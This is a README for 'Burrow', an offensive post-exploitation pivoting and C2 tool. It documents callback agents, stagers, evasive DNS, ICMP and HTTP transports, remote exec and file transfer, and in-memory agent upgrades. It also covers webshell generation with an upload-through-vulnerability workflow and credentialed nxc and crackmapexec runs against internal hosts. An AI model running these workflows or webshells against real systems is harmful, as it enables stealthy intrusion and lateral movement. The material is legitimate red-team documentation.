# Burrow v4.2.1

<p align="center">
  <img src="assets/burrow-tun-main.png" alt="Burrow" width="512" />
</p>

Multi-transport network pivoting and tunneling tool for post-exploitation network traversal. Static Go binary.

## Overview

Burrow is a static Go binary built for post-exploitation network traversal. v4 introduces a pluggable transport architecture: any tunnel (SOCKS5, relay, pivot chain) runs over any transport (Raw TCP/TLS, WebSocket, DNS, ICMP). The agent/server model uses multiplexed yamux sessions over the control channel, letting a single connection carry multiple concurrent tunnels and control messages.

Non-root mode routes sessions through SOCKS5. Root mode uses a TUN interface (server root only) or TAP interface (root on both server and agent, see below) backed by gvisor's userspace netstack for full IP-level routing without kernel module dependencies.

All traffic is encrypted: X25519 key exchange, HKDF-SHA256 key derivation, ChaCha20-Poly1305 or AES-256-GCM AEAD per frame. Agent connections use TLS with certificate fingerprint verification so agents can confirm they're talking to the right server without a CA chain.

A WebUI dashboard and interactive TUI are available for session management. The REST API is exclusively for MCP server integration. A Python companion package provides the MCP server module.

## Install / Build

Requires Go 1.24+.

```bash
# Build for current platform only (fast)
make build-local        # -> build/burrow

# Cross-compile all platforms (linux/windows/darwin, amd64+arm64)
make build              # -> build/burrow-<os>-<arch>[.exe]

# Build single platform
make build-linux-amd64
make build-linux-arm64
make build-windows-amd64

# Build all platforms + stager + preload library
make build-all
```

### Stager

The stager (`cmd/stager/`) is a minimal agent for initial access — no TUI, no TUN, no SOCKS5. Supports `raw` and `ws` transports, HMAC challenge-response auth, Ed25519-signed upgrades, and `MsgDie` permanent termination. Built separately:

```bash
# Standard stager (linux-amd64 + windows-amd64)
make build-stager       # -> build/stager-linux-amd64, build/stager-windows-amd64.exe

# Optional extra stager targets can be provided via an untracked Makefile.local (EXTRA_STAGERS)
```

Embed server address and fingerprint at compile time with `-ldflags`:

```bash
CGO_ENABLED=0 go build -ldflags="-s -w \
  -X main.defaultServer=10.0.0.1:11601 \
  -X main.defaultNoTLS=false \
  -X main.defaultFingerprint=AB:CD:EF:01 \
  -X main.defaultMasq=true" \
  -o build/stager ./cmd/stager/
```

Pre-compiled binaries are in `build/`:

| File | Platform |
|------|----------|
| `build/burrow-linux-amd64` | Linux x86_64 |
| `build/burrow-linux-arm64` | Linux ARM64 |
| `build/burrow-windows-amd64.exe` | Windows x86_64 |
| `build/burrow-darwin-amd64` | macOS Intel |
| `build/burrow-darwin-arm64` | macOS Apple Silicon |

## Transports

Select transport with `--transport <name>` on both server and agent. Both sides must use the same transport.

| Transport | Flag | Description | When to Use |
|-----------|------|-------------|-------------|
| Raw TCP/TLS | `raw` (default) | Direct TCP with TLS. Auto-generated Ed25519 self-signed certs. Fingerprint verification on agent side. | Default. Fast, reliable. Use when the network allows direct TCP. |
| WebSocket | `ws` | HTTP/HTTPS upgrade protocol. | Firewall evasion. Traffic looks like normal HTTPS. |
| DNS tunnel | `dns` | Encodes traffic in DNS queries/responses. | Restrictive networks where only DNS egress is allowed. |
| DNS-over-HTTPS | `doh` | Same DNS encoding wrapped in HTTPS requests to public DoH resolvers. Agent-side only — server uses `--transport dns`. | When DNS tunnel works but DNS traffic is being monitored. Looks like normal HTTPS browsing. |
| ICMP tunnel | `icmp` | Encodes traffic in ICMP echo payloads. | Networks where only ping is allowed. Requires raw socket privileges. |
| HTTP | `http` | HTTP polling. Traffic encoded as HTTP request/response pairs. Server provides a fake HTML cover page on GET /. | Restrictive networks where only HTTP/HTTPS egress is allowed. Works through web proxies and WAFs. |
| STDIO | `stdio` | Reads from stdin, writes to stdout. No network connection. | SSH ProxyCommand, container exec, piped input. Agent-side only — no server transport needed. |

> **Multi-transport fallback:** The agent supports comma-separated transports for automatic failover: `--transport "ws,dns"` tries WebSocket first, then falls back to DNS on reconnect. See the wiki for details.

### Transport × Method Compatibility

Not all pivoting methods work well over all transports. Low-bandwidth transports (DNS, DoH, ICMP) can technically carry any protocol, but latency and throughput make some methods impractical.

| Method | Raw TLS | WebSocket | DNS | DoH | ICMP | HTTP | Notes |
|--------|---------|-----------|-----|-----|------|------|-------|
| **SOCKS5** | ✓ Fast | ✓ Fast | ⚠ Painful | ⚠ Painful | ⚠ Last resort | ✓ Good | TCP over low-BW works but slow |
| **Port Forward** | ✓ Fast | ✓ Fast | ⚠ Usable | ⚠ Usable | ⚠ Last resort | ✓ Good | Single TCP stream over DNS/ICMP tolerable |
| **Reverse Forward** | ✓ Fast | ✓ Fast | ⚠ Usable | ⚠ Usable | ⚠ Last resort | ✓ Good | Agent→server works over any transport |
| **TUN** | ✓ Fast | ✓ Fast | ✗ Unusable | ✗ Unusable | ✗ Unusable | ⚠ Slow | Raw IP needs bandwidth |
| **TAP** | ✓ Fast | ✓ Fast | ✗ Unusable | ✗ Unusable | ✗ Unusable | ⚠ Slow | Ethernet frames need bandwidth |
| **HTTP Tunnel** | ✓ Fast | ✓ Fast | ✓ Works | ✓ Works | ⚠ Works | N/A | Standalone method; transport is carrier |
| **HTTP Proxy** | ✓ Fast | ✓ Fast | ✗ Unusable | ✗ Unusable | ✗ Unusable | ✓ Good | Needs bandwidth for large responses |
| **Pivot Chain** | ✓ Fast | ✓ Good | ⚠ Very slow | ⚠ Slow | ✗ Unusable | ⚠ Slow | Each hop adds latency |
| **Relay** | ✓ Fast | ✓ Fast | ⚠ Usable | ⚠ Usable | ⚠ Last resort | ✓ Good | Works over any bidirectional channel |

> **Key insights:** TUN/TAP over DNS/DoH/ICMP are effectively unusable (too slow for IP packets). SOCKS5 and port forwards work over any transport but expect 1–5 KB/s over DNS/DoH/ICMP. Pivot chains over DNS are technically possible but impractical.

> **STDIO transport:** The `stdio` transport (`--stdio`) uses stdin/stdout instead of a network connection. It's agent-side only — no matching server transport is needed. Commonly used with SSH ProxyCommand (`ProxyCommand burrow agent --stdio -c 127.0.0.1:11601`) or container exec. All pivoting methods (SOCKS5, port forward, TUN) work over STDIO since it's just a byte stream.

## Configuration File

Burrow supports YAML configuration files for both server and agent commands. Use `--config <path>` to load settings from a file instead of (or in addition to) CLI flags.

**Priority:** CLI flags > config file > defaults.

```bash
burrow server --config server.yaml
burrow agent --config agent.yaml
```

### Server Configuration

```yaml
listen: "0.0.0.0:11601"   # Listen address for agent connections
transport: "raw"           # raw, ws, dns, doh, icmp, http
no_tls: false              # Disable TLS (use plain TCP)
cert: ""                   # Path to TLS certificate PEM (overrides auto-generated)
key: ""                    # Path to TLS private key PEM
tui: false                 # Enable interactive TUI dashboard
webui: "0.0.0.0:9099"     # Enable WebUI on this address
mcp_api: false             # Enable REST API for MCP integration
api_token: ""              # API auth token (generated only for interactive startup)
log_file: ""               # Write server logs to file
daemon: false              # Run as background daemon
auto_bind:                 # Auto-start services when an agent connects
  - transport: "raw"       # Match agents using this transport
    action: "socks5"        # Start SOCKS5 proxy
    listen: "127.0.0.1:1080"
  - transport: "ws"         # Match WebSocket agents
    action: "tun"           # Start TUN interface
    routes_from_agent: true # Auto-add agent IPs as routes
```

### Agent Configuration

```yaml
connect: "10.0.0.1:11601"  # Required: server address to connect to
transport: "raw"            # raw, ws, dns, doh, icmp, http (comma-separated for fallback)
fp: ""                      # Expected server TLS fingerprint (SHA256)
no_tls: false               # Connect without TLS
max_retries: 3              # Max reconnection attempts (0 = infinite, default is 3)
beacon: ""                  # Beacon interval (e.g. "30s", "2m"). Empty = persistent
kill_date: ""               # Self-destruct after RFC3339 timestamp (e.g. 2026-04-15T18:00:00Z)
schedule: ""                # Only connect during hours (e.g. "08:00-18:00")
stdio: false                # Use stdin/stdout as transport (SSH ProxyCommand)
proxy_url: ""               # HTTP/HTTPS proxy URL for outbound connections
proxy_user: ""              # Proxy username (DOMAIN\user for NTLM)
proxy_pass: ""              # Proxy password
proxy_ntlm: false           # Use NTLM authentication with the proxy
```

Any CLI flag can still be used to override config file values:

```bash
burrow agent --config agent.yaml --transport dns
```

An example config file is provided at `burrow.example.yaml` in the repository root.

---

## Commands Reference

### `burrow server`

Start the proxy server that accepts agent connections.

On startup, the server generates a self-signed Ed25519 TLS certificate and prints its 4-byte short SHA256 fingerprint (e.g. `AB:CD:EF:01`). Pass this fingerprint to agents with `--fp` (or `-f`) so they can verify the server's identity — prefix matching accepts 4 or more colon-separated bytes.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--listen, -l` | `0.0.0.0:11601` | Listen address for agent connections |
| `--cert` | | Path to TLS certificate PEM file (overrides auto-generated cert) |
| `--key` | | Path to TLS private key PEM file |
| `--no-tls` | | Disable TLS (plaintext connections) |
| `--mtls` | `false` | Require mutual TLS client certificates immediately at startup |
| `--transport, -t` | `raw` | Transport protocol: `raw`, `ws`, `dns`, `icmp`, `http`, `grpc`, `quic`. Server does not support `doh` (agent-side only). |
| `--http-path` | | Custom HTTP/WebSocket endpoint path (e.g. `/api/v1/stream`) |
| `--tui` | | Launch interactive TUI dashboard |
| `--webui` | `127.0.0.1:9099` | Enable WebUI dashboard (optional `HOST:PORT` override) |
| `--mcp-api` | | Enable REST API for MCP integration |
| `--api-token` | | API authentication token (auto-generated only for interactive startup) |
| `--operators-file` | | Path to YAML/JSON multi-operator RBAC file (`admin`, `operator`, `viewer`) |
| `--log-file` | | Write server logs to file |
| `--daemon` | | Run as background daemon (requires `--log-file`) |

### `burrow agent`

Connect back to a proxy server. The agent sends a handshake containing hostname, OS, IP addresses, PID, and version. The server assigns a session ID and the agent waits for commands: tunnel requests (local, remote, relay), route management, listener requests.

The agent auto-reconnects on disconnect. Use `--max-retries` to cap reconnection attempts. On reconnect, the server automatically restores the previous session's TUN, TAP, tunnels, and routes keyed by authenticated identity. Cleartext transports (`dns`, `doh`, `icmp`) automatically negotiate end-to-end X25519 + ChaCha20-Poly1305 encryption over the shared ARQ framing layer.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--connect, -c` | (required) | Server address to connect to (`host:port`) |
| `--fp, -f` | | Expected server TLS fingerprint (SHA256). First 4 colon-separated bytes sufficient (prefix match, e.g. `AB:CD:EF:01`). |
| `--client-cert` | | Path to client certificate PEM file for standalone mTLS |
| `--client-key` | | Path to client private key PEM file for standalone mTLS |
| `--ca` | | Path to CA certificate PEM file for verifying server cert |
| `--token` | | Base64 32-byte auth token for DNS/DoH/ICMP HMAC challenge-response |
| `--max-retries` | `3` | Max reconnection attempts. `0` means infinite. |
| `--beacon` | `0` | Beacon interval between sessions (e.g. `30s`, `2m`). `0` means persistent. |
| `--kill-date` | | Self-destruct after this date/time (RFC3339, e.g. `2026-04-15T18:00:00Z`) |
| `--schedule` | | Only connect during these hours (e.g. `08:00-18:00`) |
| `--transport, -t` | `raw` | Transport protocol: `raw`, `ws`, `dns`, `doh`, `icmp`, `http`, `grpc`, `quic`. Comma-separated for fallback: `ws,dns` |
| `--http-path` | | Custom HTTP/WebSocket/DoH path |
| `--host-header` | | Custom HTTP `Host` header / gRPC authority |
| `--sni` | | Custom TLS SNI server name |
| `--header` | | Custom HTTP/gRPC headers (`Key: Value`, repeatable) |
| `--poll-jitter` | `0` | Polling jitter percentage (`0`–`100`) for HTTP/DNS/DoH transports |
| `--no-tls` | | Connect without TLS |
| `--stdio` | | Use stdin/stdout as transport (for SSH ProxyCommand or container exec) |
| `--proxy-url` | | HTTP/HTTPS proxy URL for agent outbound connections (e.g. `http://proxy.corp:8080`) |
| `--proxy-user` | | Proxy username. Use `DOMAIN\user` format for NTLM authentication |
| `--proxy-pass` | | Proxy password |
| `--proxy-ntlm` | | Use NTLM authentication with the proxy |

**Examples:**

```bash
# Basic connection
burrow agent --connect 10.0.0.1:11601

# With fingerprint verification (recommended)
burrow agent -c 10.0.0.1:11601 --fp AB:CD:EF:01

# WebSocket transport
burrow agent --connect 10.0.0.1:443 --transport ws

# DNS tunnel
burrow agent --connect 10.0.0.1:53 --transport dns

# ICMP tunnel
burrow agent --connect 10.0.0.1:0 --transport icmp

# Limit reconnection attempts
burrow agent -c 10.0.0.1:11601 --max-retries 5

# STDIO transport (for SSH ProxyCommand or container exec)
burrow agent --stdio -c 10.0.0.1:11601

# Through an NTLM-authenticated proxy
burrow agent -c 10.0.0.1:11601 --proxy-url http://proxy.corp:8080 --proxy-user "DOMAIN\user" --proxy-pass "s3cret" --proxy-ntlm
```

**Expected output:**

```
[*] Connecting to 10.0.0.1:11601 (transport: raw)
[*] TLS fingerprint verified: SHA256:a3f2c1...
[+] Session established: session-abc123
[*] Waiting for commands...
```

On disconnect, the agent sleeps and retries. With `--max-retries 0`, it retries indefinitely. On reconnect, the server automatically restores the previous session's TUN interface, TAP interface, tunnels, and routes — no manual reconfiguration needed.

The server can also send commands to connected agents via the REST API:

| API Endpoint | Action |
|---|---|
| `POST /api/sessions/{id}/sleep` | Tell agent to disconnect for N seconds (with jitter), then reconnect |
| `POST /api/sessions/{id}/upgrade` | Push a new binary to the agent. On Linux, the upgrade executes in-memory via `memfd_create` — no file on disk. On other platforms, a temp file is created and executed. |
| `DELETE /api/sessions/{id}` | Kill session (force-disconnect agent, tear down all infrastructure) |
| `POST /api/sessions/{id}/exec` | Execute a command on the agent, receive output (5-minute timeout) |
| `POST /api/sessions/{id}/download` | Download a file from the agent |
| `POST /api/sessions/{id}/upload` | Upload a file to the agent |

The sleep and upgrade features are useful for operational security: sleep lets you pause an agent during monitoring windows, and upgrade lets you push a new binary to a running agent without redeploying.

---

### `burrow session list`

List all active agent sessions. Queries the REST API. The server must be running with `--mcp-api` or `--webui` enabled.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--webui` | `127.0.0.1:9099` | WebUI server address (persistent flag on `session` command) |
| `--token` | | API authentication token |
| `--no-tls` | | Use plain HTTP instead of HTTPS (default: use HTTPS) |
| `--json` | | Output session list as JSON (session list only) |

**Example:**

```bash
burrow session list --token <api-token>
burrow session list --token <api-token> --json
burrow session list --token <api-token> --webui 127.0.0.1:9099
burrow session list --token <api-token> --no-tls --webui 127.0.0.1:9099
```

**Expected output:**

```
ID               HOSTNAME    OS      IPs              CREATED
session-abc123   target01    linux   10.0.0.5         2024-01-15 14:32:01
session-def456   winbox      windows 192.168.1.20     2024-01-15 14:45:12
```

---

### `burrow session info <session-id>`

Show detailed information about a specific session, including active tunnels and routes.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--webui` | `127.0.0.1:9099` | WebUI server address (persistent flag on `session` command) |
| `--token` | | API authentication token |
| `--no-tls` | | Use plain HTTP instead of HTTPS (default: use HTTPS) |

**Example:**

```bash
burrow session info session-abc123 --token <api-token>
```

**Expected output:**

```
Session: session-abc123
  Hostname:  target01
  OS:        linux
  IPs:       10.0.0.5, 172.16.0.1
  Status:    connected
  Created:   2024-01-15 14:32:01

Tunnels:
  ID          DIRECTION  LISTEN              REMOTE           PROTOCOL  STATUS
  tun-001     local      127.0.0.1:8080      10.0.0.5:80      tcp       active
  tun-002     remote     0.0.0.0:9090        192.168.1.10:22  tcp       active

Routes:
  CIDR            STATUS
  10.0.0.0/24     active
  192.168.1.0/24  active
```

---

### `burrow session use <session-id>`

Enter an interactive REPL for managing a specific session. The prompt is `burrow> `.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--webui` | `127.0.0.1:9099` | WebUI server address (persistent flag on `session` command) |
| `--token` | | API authentication token |
| `--no-tls` | | Use plain HTTP instead of HTTPS (default: use HTTPS) |

**Example:**

```bash
burrow session use session-abc123 --token <api-token>
```

**Interactive commands:**

| Command | Description |
|---------|-------------|
| `info` | Show session details |
| `tunnels` | List active tunnels |
| `routes` | List active routes |
| `tunnel add <direction> <listen> <remote> [protocol]` | Create a tunnel. Direction: `local`, `remote`, or `reverse`. Protocol defaults to `tcp`. |
| `tunnel rm <tunnel-id>` | Remove a tunnel |
| `route add <cidr>` | Add a network route |
| `route rm <cidr>` | Remove a network route |
| `tun start` | Start TUN interface for transparent pivoting (root required) |
| `tun stop` | Stop TUN interface |
| `tap start <cidr>` | Start TAP interface with IP/CIDR. Root required on both server and agent. |
| `tap stop` | Stop TAP interface |
| `socks5 start [listen]` | Start SOCKS5 proxy (default: `127.0.0.1:1080`) |
| `socks5 stop` | Stop SOCKS5 proxy |
| `kill` | Kill session (disconnect agent, tear down all infrastructure) |
| `help` | Show available commands |
| `exit` | Exit the REPL |

**Example session:**

```
burrow session use session-abc123
Connected to session-abc123 (target01 / linux)

burrow> info
Session: session-abc123
  Hostname: target01
  ...

burrow> tunnel add local 127.0.0.1:8080 10.0.0.5:80
[+] Tunnel created: tun-001

burrow> tunnel add remote 0.0.0.0:9090 192.168.1.10:22
[+] Tunnel created: tun-002

burrow> route add 10.0.0.0/24
[+] Route added: 10.0.0.0/24

burrow> tap start 10.10.10.200/24 22,80,445
[+] TAP interface started — 10.10.10.200/24 assigned

burrow> tunnels
ID          DIRECTION  LISTEN              REMOTE           PROTOCOL  STATUS
tun-001     local      127.0.0.1:8080      10.0.0.5:80      tcp       active
tun-002     remote     0.0.0.0:9090        192.168.1.10:22  tcp       active

burrow> tunnel rm tun-001
[+] Tunnel removed: tun-001

burrow> route rm 10.0.0.0/24
[+] Route removed: 10.0.0.0/24

burrow> exit
```

---

## Privilege Requirements

Certain features in Burrow require elevated capabilities on Linux:
- **TUN Interface** (`tun start`): Requires `CAP_NET_ADMIN` on the server (operator side). The agent does not need root.
- **TAP Interface** (`tap start`): Requires `CAP_NET_RAW` on BOTH the server and the agent.
- **ICMP Transport** (`--transport icmp`): Requires `CAP_NET_RAW` to open raw sockets for ICMP echo requests/replies on BOTH the server and agent.

You can run Burrow as root (`sudo burrow`), or grant the specific capabilities to the binary:
```bash
sudo setcap cap_net_admin,cap_net_raw+ep build/burrow-linux-amd64
```

## TUN Transparent Pivoting (Root Required)

TUN mode creates a virtual network interface on the operator's machine, enabling transparent IP-level routing to the agent's network. Unlike SOCKS5 proxying, TUN mode works with ANY protocol (TCP, UDP, ICMP) and requires no proxy configuration on tools -- traffic routes transparently through the kernel's routing table.

TUN mode uses gvisor's userspace TCP/IP stack on the agent side, so the agent does NOT need root privileges. Only the operator (server) needs root to create the TUN interface.

### How It Works

1. The operator starts TUN on a session -- this creates a `tun0` interface with a magic IP (`240.0.0.1`)
2. The operator adds routes for target subnets (e.g., `10.10.10.0/24`) pointing through the TUN interface
3. IP packets matching those routes flow through TUN -> yamux stream -> agent's netstack -> real target
4. Responses flow back the same path transparently

### Why Routes Are Manual

Routes must be added manually because the server cannot reliably determine which subnets are C2 infrastructure vs. target networks. Adding the wrong route (e.g., the C2 subnet) would create a routing loop that kills the agent connection. This is the same approach used by ligolo-ng and other professional pivoting tools.

### TUN Workflow -- TUI

```bash
# Start server with TUI as root
sudo burrow server --tui --webui
```

1. In the session list, press `Ctrl+T` to start TUN — Burrow prompts for the route CIDR (pre-filled from agent's subnet)
2. Confirm the CIDR and press `Enter` — TUN starts and the route is added in one step
3. Press `Ctrl+T` again to stop TUN
4. Additional routes can be added in the session detail view with `r`

### TUN Workflow -- CLI

```bash
# Start server as root
sudo burrow server

# In another terminal, enter the session
burrow session use <session-id>

# Start TUN interface
burrow> tun start
[+] TUN started

# Add route for target network
burrow> route add 10.10.10.0/24
[+] Route added: 10.10.10.0/24

# Now use ANY tool -- traffic routes transparently
# No proxy configuration needed!
nmap -sT -Pn 10.10.10.0/24
nxc smb 10.10.10.25 -u admin -p 'Password1!'
curl http://10.10.10.15/
ssh user@10.10.10.25

# When done
burrow> tun stop
[+] TUN stopped
```

### TUN Workflow -- Real-World Example

Scenario: You have SSH access to a dual-homed victim (10.10.155.5 on eth0, 10.10.10.5 on eth1). You want to reach the internal 10.10.10.0/24 network.

```bash
# 1. Start Burrow server (operator, as root)
sudo burrow server --tui --webui

# 2. SSH reverse tunnel to forward agent traffic
ssh -R 11601:127.0.0.1:11601 user@10.10.155.5

# 3. Run agent on victim (through the SSH tunnel)
./burrow agent --connect 127.0.0.1:11601

# 4. In TUI: press 't' to enable TUN on the new session
# 5. Press Enter, then 'r', add route: 10.10.10.0/24

# 6. Tools now work directly against the internal network:
nxc smb 10.10.10.25 -u ferrucio -p 'Winter2023!' --users
crackmapexec rdp 10.10.10.0/24
```

### Common Mistakes

| Mistake | Result | Fix |
|---------|--------|-----|
| Routing the C2 subnet through TUN | Agent connection dies (routing loop) | Only route TARGET subnets, never the C2 path |
| Forgetting `sudo` | TUN creation fails (permission denied) | Run `burrow server` as root |
| Adding overlapping routes | Traffic may not flow as expected | Use specific CIDRs, avoid /8 or /0 |
| Agent dies, routes remain | Traffic blackholed | Remove stale routes with `route rm` or `ip route del` |


### `burrow proxy socks5`

Start a SOCKS5 proxy server (RFC 1928). Supports the CONNECT method. Useful for routing arbitrary TCP traffic through an agent session without setting up explicit port forwards.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--listen, -l` | `127.0.0.1:1080` | Listen address |
| `--auth` | | Authentication credentials as `user:pass` |

**Examples:**

```bash
# Basic SOCKS5 proxy
burrow proxy socks5

# Custom listen address
burrow proxy socks5 --listen 0.0.0.0:9050

# With authentication
burrow proxy socks5 --listen 127.0.0.1:1080 --auth operator:s3cr3t
```

**Expected output:**

```
[*] SOCKS5 proxy listening on 127.0.0.1:1080
[+] Connection: 127.0.0.1:54321 -> 10.0.0.5:80 (142 bytes transferred)
[*] Shutting down. Total connections: 3, bytes transferred: 48291
```

Configure tools to use the proxy:

```bash
curl --socks5 127.0.0.1:1080 http://10.0.0.5/
proxychains nmap -sT 10.0.0.0/24
```

---

### `burrow proxy http`

Forward HTTP proxy server with CONNECT support. Handles both HTTP CONNECT tunneling (for HTTPS) and regular HTTP request forwarding. Supports optional Basic auth.

The proxy includes a Dialer hook for session routing. When used with an agent session, traffic routes through the yamux session to internal networks rather than the local network stack.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--listen, -l` | `127.0.0.1:8080` | Listen address (host:port) |
| `--auth` | | Authentication credentials as `user:pass` |

**Examples:**

```bash
# Basic HTTP proxy
burrow proxy http

# Custom listen address
burrow proxy http --listen 127.0.0.1:3128

# With Basic auth
burrow proxy http --listen 127.0.0.1:8080 --auth operator:s3cr3t
```

**Expected output:**

```
[*] HTTP proxy listening on 127.0.0.1:8080
[+] CONNECT 10.0.0.5:443 from 127.0.0.1:54321 (512 bytes transferred)
[+] GET http://internal.host/api from 127.0.0.1:54322 -> 200 OK (1024 bytes)
[*] Shutting down. Total connections: 5, bytes transferred: 92140
```

Configure tools to use the proxy:

```bash
# curl with HTTP proxy
curl -x http://127.0.0.1:8080 http://internal.host/

# Environment variable for tools that respect HTTP_PROXY
HTTP_PROXY=http://127.0.0.1:8080 wget http://internal/

# With auth
curl -x http://operator:s3cr3t@127.0.0.1:8080 http://internal.host/
```

---

### `burrow tunnel server`

HTTP tunnel server. Runs on the target machine. Accepts inbound HTTP POST requests from the attacker and relays TCP connections to internal hosts. Serves a fake "It works!" HTML cover page on GET / to blend in with normal web traffic.

This solves the egress-blocked scenario: the target has no outbound connectivity, but the attacker can reach the target's HTTP port. The server listens for HTTP requests and acts as a relay, so all pivoting traffic flows inbound from the attacker's perspective.

**Modes:**

- **Default (pivotnacci-style):** AES-256-GCM encryption, commands embedded in encrypted cookies, HTML-wrapped responses, always returns 200 OK — no detectable query strings or error codes. `--key` / `-k` is required.
- **Legacy mode** (`--basic` / `-B`): XOR encoding, `?cmd=` query-param commands, `X-Token` auth header. Modeled on neo-reGeorg's protocol. Key is optional.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--listen, -l` | `0.0.0.0:8080` | Listen address (host:port) |
| `--key, -k` | (required in default mode) | Shared encryption/authentication key |
| `--path` | `/b` | URL path for the tunnel endpoint |
| `--basic, -B` | `false` | Use legacy neo-reGeorg-style mode (XOR, query params) instead of default secure mode |

**Examples:**

```bash
# Default secure mode — AES-256-GCM, WAF evasion (--key required)
burrow tunnel server -l 0.0.0.0:8080 -k s3cret

# Default secure with custom path
burrow tunnel server -l 0.0.0.0:443 -k s3cret --path /api/health

# Legacy mode — XOR encoding, no AEAD
burrow tunnel server -l 0.0.0.0:8080 -k s3cret --basic
```

**Protocol details:**

Default mode (pivotnacci-style): commands embedded in AES-256-GCM encrypted cookies, responses wrapped in HTML with encrypted payload in `data-cfg` attribute, always 200 OK. No signaturable query strings, no error status codes. Traffic is indistinguishable from a modern web application.

Legacy mode (`--basic`): XOR-encrypted payloads, base64-encoded, `?cmd=` query params, `X-Token` HMAC SHA256 auth header.

---

### `burrow tunnel client`

HTTP tunnel client providing a local SOCKS5 proxy interface. Runs on the attacker machine. All SOCKS5 traffic is tunneled through HTTP POST requests to the server. Point your tools at the local SOCKS5 port and traffic flows through the HTTP tunnel to the target network.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--connect, -c` | (required) | Tunnel server URL (e.g. `http://target:8080/b`) |
| `--listen, -l` | `127.0.0.1:1080` | Local SOCKS5 listen address |
| `--key, -k` | (required in default mode) | Shared encryption/authentication key (must match server) |
| `--basic, -B` | `false` | Use legacy mode (must match server's `--basic` flag) |
| `--header` | | Custom HTTP header (`'Name: Value'`, repeatable) |
| `--max-retries` | `0` (infinite) | Max reconnect attempts |
| `--retry-interval` | `2s` | Initial reconnect backoff interval |

**Examples:**

```bash
# Connect using default secure mode (matches server without --basic)
burrow tunnel client -c http://target:8080/b -k s3cret

# Secure mode over HTTPS
burrow tunnel client -c https://target:443/app -k s3cret

# Legacy mode (matches server started with --basic)
burrow tunnel client -c http://target:8080/b -k s3cret --basic

# Custom local SOCKS5 port
burrow tunnel client -c http://target:8080/b -k s3cret -l 127.0.0.1:9050
```

**Full workflow (both sides):**

```bash
# On target (no outbound connectivity needed):
burrow tunnel server -l 0.0.0.0:8080 -k s3cret

# On attacker:
burrow tunnel client -c http://target:8080/b -k s3cret -l 127.0.0.1:1080

# Now route tools through the SOCKS5 proxy:
proxychains ssh user@10.0.0.20
proxychains curl http://10.0.0.30/admin
```

---

### `burrow generate webshell`

Generate tunnel webshells (PHP, ASPX, or JSP) that implement the same protocol as `burrow tunnel server`. Deploy the generated file to the target's web root, then connect with `burrow tunnel client`. Useful when you can upload files to a web server but can't deploy a binary.

The default mode is pivotnacci-style (AES-256-GCM). Use `--basic` / `-B` to generate a legacy neo-reGeorg-style webshell instead.

Generated webshells contain no identifying comments and no hardcoded strings that would fingerprint them as Burrow-related. The key is embedded at generation time.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--format, -f` | (required) | Webshell format: `php`, `aspx`, or `jsp` |
| `--key, -k` | (required in default mode) | Shared encryption/authentication key (embedded in the webshell) |
| `--output, -o` | stdout | Output file path |
| `--basic, -B` | `false` | Generate legacy neo-reGeorg-style webshell (XOR, query params) instead of default secure mode |

**Examples:**

```bash
# Default secure webshell (AES-256-GCM, pivotnacci-style) — --key required
burrow generate webshell -f php -k s3cret -o tunnel.php
burrow generate webshell -f aspx -k s3cret -o tunnel.aspx
burrow generate webshell -f jsp -k s3cret -o tunnel.jsp

# Legacy neo-reGeorg-style webshell
burrow generate webshell -f php -k s3cret --basic -o tunnel.php
```

**Workflow: generate, upload, connect:**

```bash
# Step 1: Generate the webshell on the attacker machine
burrow generate webshell -f php -k s3cret -o tunnel.php

# Step 2: Upload tunnel.php to the target web root
# (via file upload vulnerability, FTP, SCP, CMS plugin, etc.)

# Step 3: Connect with tunnel client (using matching mode)
burrow tunnel client -c http://target/tunnel.php -k s3cret -l 127.0.0.1:1080

# Step 4: Route tools through the SOCKS5 proxy
proxychains nmap -sT -Pn 10.10.10.0/24
proxychains curl http://10.10.10.5/internal-api
```

**Notes:**
- ASPX secure mode requires .NET Core 3.0+ / .NET 5+
- PHP webshells require a single-worker or sticky-session PHP-FPM setup to maintain socket persistence across requests
- The key is embedded as a derived constant — the raw key string does not appear in the generated file

---

### `burrow tunnel local`

Local port forward. Listens on a local address and forwards TCP or UDP traffic to a remote target. Equivalent to `ssh -L`.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--listen, -l` | `127.0.0.1:8080` | Local listen address |
| `--remote, -r` | (required) | Remote target address (`host:port`) |
| `--protocol, -p` | `tcp` | Protocol: `tcp` or `udp` |

**Examples:**

```bash
# Forward local 8080 to internal web server
burrow tunnel local --listen 127.0.0.1:8080 --remote 10.0.0.5:80

# Forward local 5432 to internal Postgres
burrow tunnel local --listen 127.0.0.1:5432 --remote db.internal:5432

# Listen on all interfaces
burrow tunnel local --listen 0.0.0.0:8080 --remote 10.0.0.5:80
```

**Expected output:**

```
[*] Local forward: 127.0.0.1:8080 -> 10.0.0.5:80
[+] Connection from 127.0.0.1:54321: 8192 bytes transferred
[*] Shutting down.
```

---

### `burrow tunnel remote`

Remote port forward. Listens on the given address and forwards connections to a target. Equivalent to `ssh -R`.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--listen, -l` | `0.0.0.0:9090` | Listen address |
| `--remote, -r` | (required) | Target address (`host:port`) |

**Examples:**

```bash
# Expose internal SSH on port 9090
burrow tunnel remote --listen 0.0.0.0:9090 --remote 192.168.1.10:22

# Custom listen address
burrow tunnel remote --listen 127.0.0.1:3306 --remote db.internal:3306
```

**Expected output:**

```
[*] Remote forward: 0.0.0.0:9090 -> 192.168.1.10:22
[+] Connection from 10.0.0.1:41234: 4096 bytes transferred
```

---

### `burrow tunnel reverse`

Reverse tunnel with automatic reconnection. The agent side connects out to a controller address, and the controller forwards connections to a local target. Useful when the target can't accept inbound connections.

The control channel requires TLS 1.2 or newer with mutual authentication before yamux starts. The controller verifies that the connector certificate chains to `--client-ca` and exactly matches `--client-fp`; the connector presents that certificate and pins the controller's full `--fp` SHA-256 fingerprint. Uses exponential backoff for reconnection and sends keepalive heartbeats to detect dead connections.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--connect, -c` | `0.0.0.0:8443` | Controller address to connect to (agent side) |
